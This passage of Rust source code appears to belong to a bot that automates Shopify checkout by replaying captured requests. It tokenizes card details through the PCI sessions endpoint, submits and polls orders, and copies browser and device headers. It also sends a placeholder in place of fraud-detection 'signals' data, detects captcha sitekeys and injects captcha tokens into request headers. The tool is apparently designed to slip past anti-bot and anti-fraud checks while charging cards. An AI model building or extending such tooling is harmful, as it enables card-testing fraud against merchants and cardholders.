    set_header(&mut headers, "sec-fetch-site", "cross-site")?;
    Ok((
        format!(
            "{}/number-ltr.html?identifier=&locationURL=",
            ctx.pci_base_url()
        ),
        headers,
    ))
}

/// `07-pci-card-number-iframe.curl.txt` (reqid 1455).
pub async fn pci_card_number_iframe(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers) = pci_card_number_iframe_request_parts(ctx)?;
    send_static_request(client, Method::GET, url, headers, None).await
}

fn prelude_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    let placeholder = b"<REDACTED_PRELUDE_SIGNALS_PLACEHOLDER_747_BYTES>";
    let compressed = deflate_bytes(placeholder)?;
    let mut headers = HeaderMap::new();
    ctx.device_profile.apply_generic_headers(&mut headers)?;
    set_header(
        &mut headers,
        "content-type",
        "application/vnd.prelude.signals",
    )?;
    set_header(&mut headers, "accept", "*/*")?;
    set_header(&mut headers, "origin", "https://shop.app/")?;
    set_header(&mut headers, "referer", "https://shop.app/")?;
    set_header(&mut headers, "content-encoding", "deflate")?;
    set_header(&mut headers, "x-sdk-dispatchid", &ctx.prelude_dispatch_id)?;
    set_header(
        &mut headers,
        "x-sdk-request-date",
        &ctx.prelude_request_date,
    )?;
    set_header(&mut headers, "x-sdk-key", &ctx.prelude_sdk_key)?;
    set_header(&mut headers, "x-sdk-implemented-features", "0")?;
    set_header(
        &mut headers,
        "x-sdk-user-agent",
        "Prelude/0.14.1 Core/0.3.2 (Web)",
    )?;
    set_header(&mut headers, "sec-fetch-dest", "empty")?;
    set_header(&mut headers, "sec-fetch-mode", "cors")?;
    set_header(&mut headers, "sec-fetch-site", "cross-site")?;
    set_header(&mut headers, "priority", "u=1, i")?;
    Ok((
        "https://edge.prelude.dev/v1/signals".to_string(),
        headers,
        compressed,
    ))
}

/// `08-risk-prelude-signals.curl.txt` (reqid 1670): the original body was a
/// 747-byte binary payload that was not decoded; this sends a clearly marked
/// placeholder compressed with deflate and preserves the observed headers.
pub async fn prelude_signals_placeholder(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = prelude_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn atlas_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    let query = "\n  query predictions($query: String, $countryCode: AutocompleteSupportedCountry!, $locale: String!, $location: LocationInput, $sessionToken: String!, $adapterOverride: String, $autocompletionFieldOverride: String) {\n    predictions(query: $query, countryCode: $countryCode, locale: $locale, location: $location, sessionToken: $sessionToken, adapterOverride: $adapterOverride, autocompletionFieldOverride: $autocompletionFieldOverride) {\n      addressId\n      description\n      completionService\n      matchedSubstrings {\n        length\n        offset\n      }\n    }\n  }\n";
    let mut headers = HeaderMap::new();
    ctx.device_profile.apply_generic_headers(&mut headers)?;
    set_header(&mut headers, "content-type", "application/json")?;
    set_header(&mut headers, "accept", "*/*")?;
    set_header(&mut headers, "origin", "https://checkout.shopify.com/")?;
    set_header(&mut headers, "referer", "https://checkout.shopify.com/")?;
    set_header(
        &mut headers,
        "x-client-request-id",
        &ctx.atlas_client_request_id,
    )?;
    set_header(&mut headers, "x-shop-id", OBSERVED_SHOP_ID)?;
    let body = json_body(&json!({
        "operationName": "predictions",
        "query": query,
        "variables": {
            "query": ctx.address1,
            "countryCode": ctx.country_code,
            "location": {"longitude": 75.6268, "latitude": 30.5786},
            "locale": "en-GB",
            "sessionToken": ctx.atlas_session_token,
            "autocompletionFieldOverride": "address1",
        },
    }))?;
    Ok((
        "https://atlas.shopifysvc.com/graphql".to_string(),
        headers,
        body,
    ))
}

/// `11-atlas-address-predictions.curl.txt` (reqid 1726).
pub async fn atlas_address_predictions(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = atlas_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn pci_sessions_request_parts(
    ctx: &FlowContext,
    card: &CardInput,
) -> Result<(String, HeaderMap, Vec<u8>)> {
    pci_sessions_request_parts_with_scope(ctx, card, &ctx.payment_session_scope_or_host())
}

fn pci_sessions_request_parts_with_scope(
    ctx: &FlowContext,
    card: &CardInput,
    payment_session_scope: &str,
) -> Result<(String, HeaderMap, Vec<u8>)> {
    let mut body = pci_sessions_body(ctx, card);
    if let Some(object) = body.as_object_mut() {
        object.insert(
            "payment_session_scope".to_string(),
            json!(payment_session_scope),
        );
    }
    let mut headers = HeaderMap::new();
    ctx.device_profile.apply_generic_headers(&mut headers)?;
    set_header(&mut headers, "content-type", "application/json")?;
    set_header(&mut headers, "accept", "application/json")?;
    set_header(
        &mut headers,
        "origin",
        &format!("https://{}/", ctx.pci_host),
    )?;
    set_header(
        &mut headers,
        "referer",
        &format!(
            "{}/number-ltr.html?identifier=&locationURL=",
            ctx.pci_base_url()
        ),
    )?;
    set_header(
        &mut headers,
        "shopify-identification-signature",
        &ctx.identification_signature,
    )?;
    set_header(&mut headers, "sec-fetch-dest", "empty")?;
    set_header(&mut headers, "sec-fetch-mode", "cors")?;
    set_header(&mut headers, "sec-fetch-site", "same-origin")?;
    set_header(&mut headers, "priority", "u=1, i")?;
    Ok((
        format!("https://{}/sessions", ctx.pci_host),
        headers,
        json_body(&body)?,
    ))
}

/// `14-pci-sessions-tokenize.curl.txt` (reqid 1868): PCI tokenization POST.
pub async fn pci_sessions_tokenize(
    client: &Client,
    ctx: &FlowContext,
    card: &CardInput,
) -> Result<Response> {
    let (url, headers, body) = pci_sessions_request_parts(ctx, card)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn submit_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    let body = submit_request_body(ctx);
    let gzipped = gzip_json_body(&body)?;
    let headers = checkout_document_headers(ctx, true)?;
    Ok((
        format!(
            "{}/checkouts/internal/graphql/persisted?operationName=SubmitForCompletion",
            ctx.site
        ),
        headers,
        gzipped,
    ))
}

/// `15-submit-for-completion.curl.txt` (reqid 1876): gzipped persisted submit.
pub async fn submit_for_completion(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = submit_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn submit_ap_mutation_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    let body = submit_request_body_ap_mutation(ctx);
    let headers = checkout_document_headers(ctx, false)?;
    Ok((
        format!(
            "{}/checkouts/unstable/graphql?operationName=SubmitForCompletion",
            ctx.site.trim_end_matches('/')
        ),
        headers,
        json_body(&body)?,
    ))
}

/// Submit using the full GraphQL mutation copied from `rust-sh/ap.py`.
/// Additive path only: existing persisted `submit_for_completion` is unchanged.
pub async fn submit_for_completion_ap_mutation(
    client: &Client,
    ctx: &FlowContext,
) -> Result<Response> {
    let (url, headers, body) = submit_ap_mutation_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn submit_ap_flow_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    let body = submit_request_body_ap_flow(ctx);
    let headers = checkout_document_headers(ctx, false)?;
    Ok((
        format!(
            "{}/checkouts/unstable/graphql?operationName=SubmitForCompletion",
            ctx.site.trim_end_matches('/')
        ),
        headers,
        json_body(&body)?,
    ))
}

/// Submit using the ap.py-aligned full submit body.
/// Additive path only: existing persisted and direct mutation paths are unchanged.
pub async fn submit_for_completion_ap_flow(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = submit_ap_flow_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn poll_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap, Vec<u8>)> {
    let body = poll_request_body(ctx);
    let headers = checkout_document_headers(ctx, false)?;
    Ok((
        format!(
            "{}/checkouts/internal/graphql/persisted?operationName=PollForReceipt",
            ctx.site
        ),
        headers,
        json_body(&body)?,
    ))
}

/// `16-poll-for-receipt.curl.txt` (reqid 1891): persisted poll, plain JSON
/// body (no `content-encoding: gzip` observed).
pub async fn poll_for_receipt(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = poll_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn hcaptcha_api_request_parts(ctx: &FlowContext) -> Result<(String, HeaderMap)> {
    let mut headers = HeaderMap::new();
    ctx.device_profile.apply_user_agent_language(&mut headers)?;
    set_header(&mut headers, "accept", "*/*")?;
    set_header(&mut headers, "origin", &ctx.site_origin)?;
    set_header(&mut headers, "referer", &ctx.site_origin)?;
    Ok((
        "https://js.hcaptcha.com/1/api.js?onload=hCaptchaOnLoad&render=explicit&sentry=false&hl=en-GB&uj=false".to_string(),
        headers,
    ))
}

/// `17-hcaptcha-api.curl.txt` (reqid 1907): hCaptcha loader script GET.
pub async fn hcaptcha_api_js(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers) = hcaptcha_api_request_parts(ctx)?;
    send_static_request(client, Method::GET, url, headers, None).await
}

fn hcaptcha_checksiteconfig_request_parts(
    ctx: &FlowContext,
) -> Result<(String, HeaderMap, Vec<u8>)> {
    let url = format!(
        "https://api.hcaptcha.com/checksiteconfig?v={}&host=minky.com&sitekey={}&sc=1&swa=1&spst=1",
        OBSERVED_HCAPTCHA_VERSION, OBSERVED_HCAPTCHA_SITEKEY
    );
    let mut headers = HeaderMap::new();
    ctx.device_profile.apply_generic_headers(&mut headers)?;
    set_header(&mut headers, "content-type", "text/plain")?;
    set_header(&mut headers, "accept", "application/json")?;
    set_header(&mut headers, "origin", "https://newassets.hcaptcha.com/")?;
    set_header(&mut headers, "referer", "https://newassets.hcaptcha.com/")?;
    set_header(&mut headers, "cookie", &ctx.cookie)?;
    set_header(&mut headers, "sec-fetch-dest", "empty")?;
    set_header(&mut headers, "sec-fetch-mode", "cors")?;
    set_header(&mut headers, "sec-fetch-site", "same-site")?;
    set_header(&mut headers, "sec-fetch-storage-access", "active")?;
    set_header(&mut headers, "priority", "u=1, i")?;
    Ok((url, headers, Vec::new()))
}

/// `18-hcaptcha-checksiteconfig.curl.txt` (reqid 1924): empty POST with
/// `content-type: text/plain` from `newassets.hcaptcha.com`.
pub async fn hcaptcha_checksiteconfig(client: &Client, ctx: &FlowContext) -> Result<Response> {
    let (url, headers, body) = hcaptcha_checksiteconfig_request_parts(ctx)?;
    send_static_request(client, Method::POST, url, headers, Some(body)).await
}

fn find_quoted_attribute(html: &str, attr: &str) -> Option<String> {
    let lower = html.to_ascii_lowercase();
    let needle = attr.to_ascii_lowercase();
    let bytes = lower.as_bytes();
    let mut search = 0usize;
    while let Some(relative) = lower[search..].find(&needle) {
        let index = search + relative;
        let boundary_ok = index == 0
            || !(bytes[index - 1].is_ascii_alphanumeric()
                || bytes[index - 1] == b'-'
                || bytes[index - 1] == b'_');
        let mut cursor = index + needle.len();
        if boundary_ok {
            while cursor < bytes.len() && bytes[cursor].is_ascii_whitespace() {
                cursor += 1;
            }
            if cursor < bytes.len() && bytes[cursor] == b'=' {
                cursor += 1;
                while cursor < bytes.len() && bytes[cursor].is_ascii_whitespace() {
                    cursor += 1;
                }
                if cursor < bytes.len() && (bytes[cursor] == b'"' || bytes[cursor] == b'\'') {
                    let quote = bytes[cursor];
                    cursor += 1;
                    let start = cursor;
                    while cursor < bytes.len() && bytes[cursor] != quote {
                        cursor += 1;
                    }
                    if cursor > start {
                        return Some(html[start..cursor].to_string());
                    }
                }
            }
        }
        search = index + needle.len();
    }
    None
}

fn find_quoted_call_argument(html: &str, marker: &str) -> Option<String> {
    let lower = html.to_ascii_lowercase();
    let marker_lower = marker.to_ascii_lowercase();
    let index = lower.find(&marker_lower)?;
    let bytes = lower.as_bytes();
    let mut cursor = index + marker_lower.len();
    while cursor < bytes.len() && bytes[cursor].is_ascii_whitespace() {
        cursor += 1;
    }
    if cursor >= bytes.len() || bytes[cursor] != b'(' {
        return None;
    }
    cursor += 1;
    while cursor < bytes.len() && bytes[cursor].is_ascii_whitespace() {
        cursor += 1;
    }
    if cursor >= bytes.len() || (bytes[cursor] != b'"' && bytes[cursor] != b'\'') {
        return None;
    }
    let quote = bytes[cursor];
    cursor += 1;
    let start = cursor;
    while cursor < bytes.len() && bytes[cursor] != quote {
        cursor += 1;
    }
    if cursor > start {
        Some(html[start..cursor].to_string())
    } else {
        None
    }
}

fn find_turnstile_sitekey(html: &str) -> Option<String> {
    let lower = html.to_ascii_lowercase();
    let mut search = 0usize;
    while let Some(relative) = lower[search..].find("cf-turnstile") {
        let index = search + relative;
        let end = lower[index..]
            .find('>')
            .map(|offset| index + offset)
            .unwrap_or(html.len());
        if let Some(sitekey) = find_quoted_attribute(&html[index..end], "data-sitekey") {
            return Some(sitekey);
        }
        search = index + "cf-turnstile".len();
    }
    let render_index = lower.find("turnstile.render")?;
    let rest = &html[render_index..];
    let rest_lower = rest.to_ascii_lowercase();
    let sitekey_index = rest_lower.find("sitekey")?;
    let bytes = rest_lower.as_bytes();
    let mut cursor = sitekey_index + "sitekey".len();
    while cursor < bytes.len() && bytes[cursor].is_ascii_whitespace() {
        cursor += 1;
    }
    if cursor >= bytes.len() || bytes[cursor] != b':' {
        return None;
    }
    cursor += 1;
    while cursor < bytes.len() && bytes[cursor].is_ascii_whitespace() {
        cursor += 1;
    }
    if cursor >= bytes.len() || (bytes[cursor] != b'"' && bytes[cursor] != b'\'') {
        return None;
    }
    let quote = bytes[cursor];
    cursor += 1;
    let start = cursor;
    while cursor < bytes.len() && bytes[cursor] != quote {
        cursor += 1;
    }
    if cursor > start {
        Some(rest[start..cursor].to_string())
    } else {
        None
    }
}

/// Detect a checkout-page captcha and return `(captcha_type, sitekey)` using
/// the same indicators as `rust-sh/ap.py` (`hcaptcha_motion`,
/// `recaptchaV3`, `turnstile`). Returns `None` when no indicator/sitekey is
/// found. Pure/offline; no network calls.
pub fn detect_captcha_from_html(html: &str) -> Option<(String, String)> {
    let lower = html.to_ascii_lowercase();
    if lower.contains("hcaptcha") {
        if let Some(sitekey) = find_quoted_attribute(html, "data-sitekey") {
            return Some(("hcaptcha_motion".to_string(), sitekey));
        }
    }
    if lower.contains("recaptcha") {
        if let Some(sitekey) = find_quoted_call_argument(html, "grecaptcha.execute")
            .or_else(|| find_quoted_attribute(html, "data-sitekey"))
        {
            return Some(("recaptchaV3".to_string(), sitekey));
        }
    }
    if lower.contains("turnstile") {
        if let Some(sitekey) = find_turnstile_sitekey(html) {
            return Some(("turnstile".to_string(), sitekey));
        }
    }
    None
}

fn captcha_refresh_headers(ctx: &FlowContext, token: &str) -> Result<HeaderMap> {
    let mut headers = HeaderMap::new();
    ctx.device_profile.apply_generic_headers(&mut headers)?;
    set_header(
        &mut headers,
        "accept",
        "text/html,application/xhtml+xml,*/*;q=0.8",
    )?;
    set_header(&mut headers, "x-captcha-token", token)?;
    set_header(&mut headers, "x-turnstile-token", token)?;
    set_header(&mut headers, "x-hcaptcha-token", token)?;
    let site = ctx.site.trim_end_matches('/');
    set_header(&mut headers, "origin", site)?;
    set_header(&mut headers, "referer", &format!("{site}/"))?;
    Ok(headers)
}

// ---------------------------------------------------------------------------
// Dynamic cookie jar
// ---------------------------------------------------------------------------

/// A cookie captured from a `Set-Cookie` response header.
///
/// Fields are public for inspection/tests, but `Debug` and `Display` redact
/// [`CapturedCookie::value`]. Raw values are only exposed through the fields or
/// serialized for request injection by [`CapturedCookieJar::cookie_header_for`].
#[derive(Clone, PartialEq, Eq)]
pub struct CapturedCookie {
    pub name: String,
    pub value: String,
    pub domain: String,
    pub path: String,
    pub secure: bool,
    pub http_only: bool,
    pub same_site: Option<String>,
    pub expires: Option<SystemTime>,
    pub max_age: Option<i64>,
    pub host_only: bool,
}

impl CapturedCookie {
    fn is_expired_at(&self, now: SystemTime) -> bool {
        if matches!(self.max_age, Some(max_age) if max_age <= 0) {
            return true;
        }
        matches!(self.expires, Some(expires) if expires <= now)
    }

    /// Whether the cookie is expired relative to the current clock.
    pub fn is_expired(&self) -> bool {
        self.is_expired_at(SystemTime::now())
    }

    /// Copy of the cookie with its value removed.
    pub fn redacted(&self) -> RedactedCookie {
        RedactedCookie {
            name: self.name.clone(),
            domain: self.domain.clone(),
            path: self.path.clone(),
            secure: self.secure,
            http_only: self.http_only,
            same_site: self.same_site.clone(),
            expired: self.is_expired(),
        }
    }

    fn same_key(&self, name: &str, domain: &str, path: &str) -> bool {
        self.name == name && self.domain == domain && self.path == path
    }
}

impl fmt::Debug for CapturedCookie {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("CapturedCookie")
            .field("name", &self.name)
            .field("value", &"<redacted>")
            .field("domain", &self.domain)
            .field("path", &self.path)
            .field("secure", &self.secure)
            .field("http_only", &self.http_only)
            .field("same_site", &self.same_site)
            .field("expires", &self.expires)
            .field("max_age", &self.max_age)
            .field("host_only", &self.host_only)
            .finish()
    }
}

impl fmt::Display for CapturedCookie {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "CapturedCookie(name={}, value=<redacted>, domain={}, path={}, secure={}, http_only={})",
            self.name, self.domain, self.path, self.secure, self.http_only
        )
    }
}

/// Cookie metadata safe to print/store in snapshots (no cookie value).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RedactedCookie {
    pub name: String,
    pub domain: String,
    pub path: String,
    pub secure: bool,
    pub http_only: bool,
    pub same_site: Option<String>,
    pub expired: bool,
}

/// Custom cookie jar parsed from `Set-Cookie` headers across redirect hops.
#[derive(Clone, Default)]
pub struct CapturedCookieJar {
    cookies: Vec<CapturedCookie>,
}

impl fmt::Debug for CapturedCookieJar {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("CapturedCookieJar")
            .field("cookies", &self.cookies)
            .finish()
    }
}

impl fmt::Display for CapturedCookieJar {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "CapturedCookieJar({} cookies, values redacted)",
            self.len()
        )
    }
}

impl CapturedCookieJar {
    pub fn new() -> Self {
        Self::default()
    }

    /// Number of currently non-expired cookies.
    pub fn len(&self) -> usize {
        let now = SystemTime::now();
        self.cookies
            .iter()
            .filter(|cookie| !cookie.is_expired_at(now))
            .count()
    }

    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }

    pub fn clear(&mut self) {
        self.cookies.clear();
    }

    /// Raw cookie records (use [`Self::redacted_cookies`] for safe output).
    pub fn cookies(&self) -> &[CapturedCookie] {
        &self.cookies
    }

    pub fn redacted_cookies(&self) -> Vec<RedactedCookie> {
        let now = SystemTime::now();
        self.cookies
            .iter()
            .filter(|cookie| !cookie.is_expired_at(now))
            .map(CapturedCookie::redacted)
            .collect()
    }

    /// Parse and apply all `Set-Cookie` headers from a response.
    pub fn apply_response_headers(&mut self, headers: &HeaderMap, request_url: &Url) -> usize {
        let now = SystemTime::now();
        let mut applied = 0;
        for value in headers.get_all("set-cookie").iter() {
            if let Ok(text) = value.to_str() {
                if self.apply_set_cookie_at(text, request_url, now) {
                    applied += 1;
                }
            }
        }
        applied
    }

    /// Parse and apply one `Set-Cookie` header against the request URL.
    pub fn apply_set_cookie(&mut self, header_value: &str, request_url: &Url) -> bool {
        self.apply_set_cookie_at(header_value, request_url, SystemTime::now())
    }

    /// Deterministic variant of [`Self::apply_set_cookie`] for tests.
    pub fn apply_set_cookie_at(
        &mut self,
        header_value: &str,
        request_url: &Url,
        now: SystemTime,
    ) -> bool {
        let Some(parsed) = parse_set_cookie_header(header_value, request_url, now) else {
            return false;
        };
        match parsed {
            ParsedSetCookie::Delete { name, domain, path } => {
                self.cookies
                    .retain(|cookie| !cookie.same_key(&name, &domain, &path));
                true
            }
            ParsedSetCookie::Store(cookie) => {
                if let Some(existing) = self
                    .cookies
                    .iter_mut()
                    .find(|item| item.same_key(&cookie.name, &cookie.domain, &cookie.path))
                {
                    *existing = cookie;
                } else {
                    self.cookies.push(cookie);
                }
                true
            }
        }
    }

    /// Serialize the matching cookies for `url` as a `Cookie` header value.
    /// Returns `None` when no cookie matches.
    pub fn cookie_header_for(&self, url: &Url) -> Option<String> {
        self.cookie_header_for_at(url, SystemTime::now())
    }

    fn cookie_header_for_at(&self, url: &Url, now: SystemTime) -> Option<String> {
        let host = url.host_str()?.trim().to_ascii_lowercase();
        let secure_scheme = matches!(url.scheme(), "https" | "wss");
        let request_path = if url.path().is_empty() {
            "/"
        } else {
            url.path()
        };
        let mut matching: Vec<&CapturedCookie> = self
            .cookies
            .iter()
            .filter(|cookie| {
                !cookie.is_expired_at(now)
                    && cookie_domain_matches(cookie, &host)
                    && cookie_path_matches(request_path, &cookie.path)
                    && (!cookie.secure || secure_scheme)
            })
            .collect();
        matching.sort_by(|a, b| {
            b.path
                .len()
                .cmp(&a.path.len())
                .then_with(|| a.name.cmp(&b.name))
        });
        if matching.is_empty() {
            return None;
        }
        Some(
            matching
                .iter()
                .map(|cookie| format!("{}={}", cookie.name, cookie.value))
                .collect::<Vec<_>>()
                .join("; "),
        )
    }
}

enum ParsedSetCookie {
    Delete {
        name: String,
        domain: String,
        path: String,
    },
    Store(CapturedCookie),
}

fn default_cookie_path(request_path: &str) -> String {
    if request_path.is_empty() || !request_path.starts_with('/') {
        return "/".to_string();
    }
    match request_path.rfind('/') {
        Some(0) | None => "/".to_string(),
        Some(index) => request_path[..index].to_string(),
    }
}

fn domain_matches(host: &str, domain: &str) -> bool {
    if host == domain {
        return true;
    }
    if host.len() <= domain.len() || !host.ends_with(domain) {
        return false;
    }
    host.as_bytes().get(host.len() - domain.len() - 1).copied() == Some(b'.')
}

fn cookie_domain_matches(cookie: &CapturedCookie, host: &str) -> bool {
    if cookie.host_only {
        host == cookie.domain
    } else {
        domain_matches(host, &cookie.domain)
    }
}

fn cookie_path_matches(request_path: &str, cookie_path: &str) -> bool {
    if request_path == cookie_path {
        return true;
    }
    if !request_path.starts_with(cookie_path) {
        return false;
    }
    if cookie_path.ends_with('/') {
        return true;
    }
    request_path.as_bytes().get(cookie_path.len()).copied() == Some(b'/')
}

fn parse_set_cookie_header(
    header_value: &str,
    request_url: &Url,
    now: SystemTime,
) -> Option<ParsedSetCookie> {
    let request_host = request_url.host_str()?.trim().to_ascii_lowercase();
    if request_host.is_empty() {
        return None;
    }
    let mut segments = header_value.split(';');
    let first = segments.next()?.trim();
    let (name, value) = first.split_once('=')?;
    let name = name.trim();
    if name.is_empty() {
        return None;
    }
    let value = value.trim();
    let value = if value.len() >= 2
        && value.starts_with('"')
        && value.ends_with('"')
        && value[1..value.len() - 1].find('"').is_none()
    {
        &value[1..value.len() - 1]
    } else {
        value
    };

    let request_host_for_ip = request_host.trim_start_matches('[').trim_end_matches(']');
    let request_host_is_ip = request_host_for_ip.parse::<std::net::IpAddr>().is_ok();
    let mut domain: Option<String> = None;
    let mut domain_is_ip = false;
    let mut path: Option<String> = None;
    let mut secure = false;
    let mut http_only = false;
    let mut same_site: Option<String> = None;
    let mut expires: Option<SystemTime> = None;
    let mut max_age: Option<i64> = None;

    for raw_attr in segments {
        let attr = raw_attr.trim();
        if attr.is_empty() {
            continue;
        }
        let (attr_name, attr_value) = match attr.split_once('=') {
            Some((name, value)) => (name.trim().to_ascii_lowercase(), value.trim()),
            None => (attr.to_ascii_lowercase(), ""),
        };
        match attr_name.as_str() {
            "domain" => {
                let normalized = attr_value.trim_start_matches('.').to_ascii_lowercase();
                if !normalized.is_empty() {
                    if request_host_is_ip {
                        let normalized_ip =
                            normalized.trim_start_matches('[').trim_end_matches(']');
                        if normalized_ip != request_host_for_ip {
                            return None;
                        }
                        domain = Some(request_host.clone());
                        domain_is_ip = true;
                    } else {
                        // Reject TLD/public-suffix-like over-broad domains
                        // (e.g. Domain=com for minky.com) and unrelated hosts.
                        if !normalized.contains('.') || !domain_matches(&request_host, &normalized)
                        {
                            return None;
                        }
                        domain = Some(normalized);
                    }
                }
            }
            "path" => {
                if attr_value.starts_with('/') {
                    path = Some(attr_value.to_string());
                }
            }
            "max-age" => {
                if let Ok(parsed) = attr_value.parse::<i64>() {
                    max_age = Some(parsed);
                }
            }
            "expires" => {
                expires = parse_http_date(attr_value);
            }
            "secure" => secure = true,
            "httponly" => http_only = true,
            "samesite" => {
                if !attr_value.is_empty() {
                    same_site = Some(attr_value.to_string());
                }
            }
            _ => {}
        }
    }

    let (domain, host_only) = match domain {
        Some(domain) => (domain, domain_is_ip),
        None => (request_host, true),
    };
    let path = path.unwrap_or_else(|| default_cookie_path(request_url.path()));

    let mut delete_cookie = false;
    if let Some(max_age_value) = max_age {
        if max_age_value <= 0 {
            delete_cookie = true;
        } else if let Some(expiry) = now.checked_add(Duration::from_secs(max_age_value as u64)) {
            expires = Some(expiry);
        }
    } else if let Some(expiry) = expires {
        if expiry <= now {
            delete_cookie = true;
        }
    }

    if delete_cookie {
        return Some(ParsedSetCookie::Delete {
            name: name.to_string(),
            domain,
            path,
        });
    }

    Some(ParsedSetCookie::Store(CapturedCookie {
        name: name.to_string(),
        value: value.to_string(),
        domain,
        path,
        secure,
        http_only,
        same_site,
        expires,
        max_age,
        host_only,
    }))
}

fn parse_http_date(input: &str) -> Option<SystemTime> {
    let text = input.trim();
    if text.is_empty() {
        return None;
    }
    let (day, month, year, time) = if let Some((_, rest)) = text.split_once(',') {
        let tokens: Vec<&str> = rest.split_whitespace().collect();
        if tokens.is_empty() {
            return None;
        }
        if tokens[0].contains('-') {
            // RFC 850: Sunday, 06-Nov-94 08:49:37 GMT
            if tokens.len() < 3 {
                return None;
            }
            let date_parts: Vec<&str> = tokens[0].split('-').collect();
            if date_parts.len() != 3 {
                return None;
            }
            (date_parts[0], date_parts[1], date_parts[2], tokens[1])
        } else {
            // IMF-fixdate: Sun, 06 Nov 1994 08:49:37 GMT
            if tokens.len() < 4 {
                return None;
            }
            (tokens[0], tokens[1], tokens[2], tokens[3])
        }
    } else {
        // asctime: Sun Nov  6 08:49:37 1994
        let tokens: Vec<&str> = text.split_whitespace().collect();
        if tokens.len() < 5 {
            return None;
        }
        (tokens[2], tokens[1], tokens[4], tokens[3])
    };
    let day: u32 = day.parse().ok()?;
    let month = parse_month(month)?;
    let mut year: i64 = year.parse().ok()?;
    if year < 100 {
        year += if year >= 70 { 1900 } else { 2000 };
    }
    let time_parts: Vec<&str> = time.split(':').collect();
    if time_parts.len() != 3 {
        return None;
    }
    let hour: i64 = time_parts[0].parse().ok()?;
    let minute: i64 = time_parts[1].parse().ok()?;
    let second: i64 = time_parts[2].parse().ok()?;
    if !(1..=31).contains(&day) || hour > 23 || minute > 59 || second > 60 {
        return None;
    }
    let days = days_from_civil(year, month, day);
    let seconds = days
        .checked_mul(86_400)?
        .checked_add(hour * 3_600 + minute * 60 + second)?;
    if seconds >= 0 {
        UNIX_EPOCH.checked_add(Duration::from_secs(seconds as u64))
    } else {
        UNIX_EPOCH.checked_sub(Duration::from_secs(seconds.unsigned_abs()))
    }
}

fn parse_month(month: &str) -> Option<u32> {
    match month.to_ascii_lowercase().as_str() {
        "jan" => Some(1),
        "feb" => Some(2),
        "mar" => Some(3),
        "apr" => Some(4),
        "may" => Some(5),
        "jun" => Some(6),
        "jul" => Some(7),
        "aug" => Some(8),
        "sep" => Some(9),
        "oct" => Some(10),
        "nov" => Some(11),
        "dec" => Some(12),
        _ => None,
    }
}

fn days_from_civil(year: i64, month: u32, day: u32) -> i64 {
    let year = if month <= 2 { year - 1 } else { year };
    let era = if year >= 0 { year } else { year - 399 } / 400;
    let year_of_era = year - era * 400;
    let shifted_month = (month as i64 + 9) % 12;
    let day_of_year = (153 * shifted_month + 2) / 5 + day as i64 - 1;
    let day_of_era = year_of_era * 365 + year_of_era / 4 - year_of_era / 100 + day_of_year;
    era * 146_097 + day_of_era - 719_468
}

// ---------------------------------------------------------------------------
// Dynamic session / captured state
// ---------------------------------------------------------------------------

/// Maximum redirect hops followed manually by [`DynamicSession`].
pub const MAX_REDIRECTS: usize = 10;
/// Number of lowercase alphanumeric suffix characters in an attempt token.
pub const ATTEMPT_TOKEN_SUFFIX_LEN: usize = 10;

/// JSON/HTML-derived values captured at runtime that are not represented by a
/// dedicated [`FlowContext`] field (or need extra metadata).
#[derive(Clone, Default)]
pub struct CapturedFields {
    pub final_url: Option<String>,
    pub checkout_url: Option<String>,
    pub checkout_id: Option<String>,
    pub checkout_token_param: Option<String>,
    pub checkout_url_token: Option<String>,
    pub rctx: Option<String>,
    pub session_token_refresh: Option<String>,
    pub source_token: Option<String>,
    pub commit_sha: Option<String>,
    pub hosted_fields_url: Option<String>,
    /// PCI `card_fields.js` URL discovered in checkout HTML/scripts when
    /// `hostedFieldsUrl` is absent; used only to derive PCI host/build path.
    pub card_fields_url: Option<String>,
    pub pci_sessions_url: Option<String>,
    pub vault_domain: Option<String>,
    pub receipt_poll_delay_ms: Option<u64>,
    pub payment_flexibility_terms_id: Option<String>,
    pub transformer_fingerprint_v2: Option<String>,
    pub checkpoint_data: Option<String>,
    pub submit_result_type: Option<String>,
    pub submit_status: Option<String>,
    pub submit_receipt_type: Option<String>,
    /// First safe GraphQL/submit error code (never localized message/PII).
    pub submit_first_error_code: Option<String>,
    pub poll_receipt_type: Option<String>,
    pub poll_error_type: Option<String>,
    pub action_type: Option<String>,
    pub action_offer_type: Option<String>,
    pub action_challenge_type: Option<String>,
    pub processing_error_code: Option<String>,
    pub poll_graphql_error_code: Option<String>,
    /// Safe error detail when PCI `/sessions` lacks a vault session `id`.
    pub pci_sessions_error: Option<String>,
    pub has_offsite_payment_method: Option<bool>,
    pub recovery_action: Value,
    pub captcha_required: bool,
    pub checkout_id_captured: bool,
    pub checkout_token_captured: bool,
